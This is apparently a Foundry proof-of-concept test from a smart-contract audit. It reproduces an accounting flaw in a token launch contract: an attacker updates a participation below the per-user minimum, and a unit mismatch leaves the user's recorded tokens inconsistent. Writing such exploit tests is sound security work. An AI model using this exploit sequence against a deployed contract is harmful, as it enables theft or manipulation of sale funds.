// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_39_L05_r1 is ExhibitHarness {
    bytes32 private constant GROUP_ID = keccak256("L05_GROUP");
    bytes32 private constant USER_ID = keccak256("L05_USER");
    bytes32 private constant PART_ID_1 = keccak256("L05_PART_1");
    bytes32 private constant PART_ID_2 = keccak256("L05_PART_2");

    function _createGroup() private returns (bytes32 groupId) {
        groupId = GROUP_ID;
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(admin.addr);
        launch.createLaunchGroup(groupId, address(currency), cfg, settings);
        vm.stopPrank();
    }

    function _fundAttacker(address attacker) private {
        vm.prank(user1);
        currency.transfer(attacker, 1000);
    }

    function _participate(address attacker, bytes32 groupId, bytes32 partId, bytes32 userId) private {
        uint256 tokenAmount = 1000 * 10 ** launch.tokenDecimals();
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: attacker,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 currencyAmount = _getCurrencyAmount(groupId, address(currency), tokenAmount);
        vm.startPrank(attacker);
        currency.approve(address(launch), currencyAmount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateDown(address attacker, bytes32 groupId, bytes32 prevId, bytes32 newId, bytes32 userId) private {
        uint256 newTokenAmount = 499 * 10 ** launch.tokenDecimals();
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: attacker,
            tokenAmount: newTokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        bytes32 groupId = _createGroup();
        _fundAttacker(attacker);

        _participate(attacker, groupId, PART_ID_1, USER_ID);
        _updateDown(attacker, groupId, PART_ID_1, PART_ID_2, USER_ID);

        ParticipationInfo memory info = launch.getParticipationInfo(PART_ID_2);
        uint256 min = launch.getLaunchGroupSettings(groupId).minTokenAmountPerUser;
        uint256 userTokens = launch.getUserTokensByLaunchGroup(groupId, USER_ID);

        assertLt(info.tokenAmount, min, "new tokenAmount should be below min");
        assertGe(userTokens, min, "userTokens should remain above min due to unit mismatch");
        assertTrue(userTokens != info.tokenAmount, "accounting mismatch between userTokens and participation");
    }
}
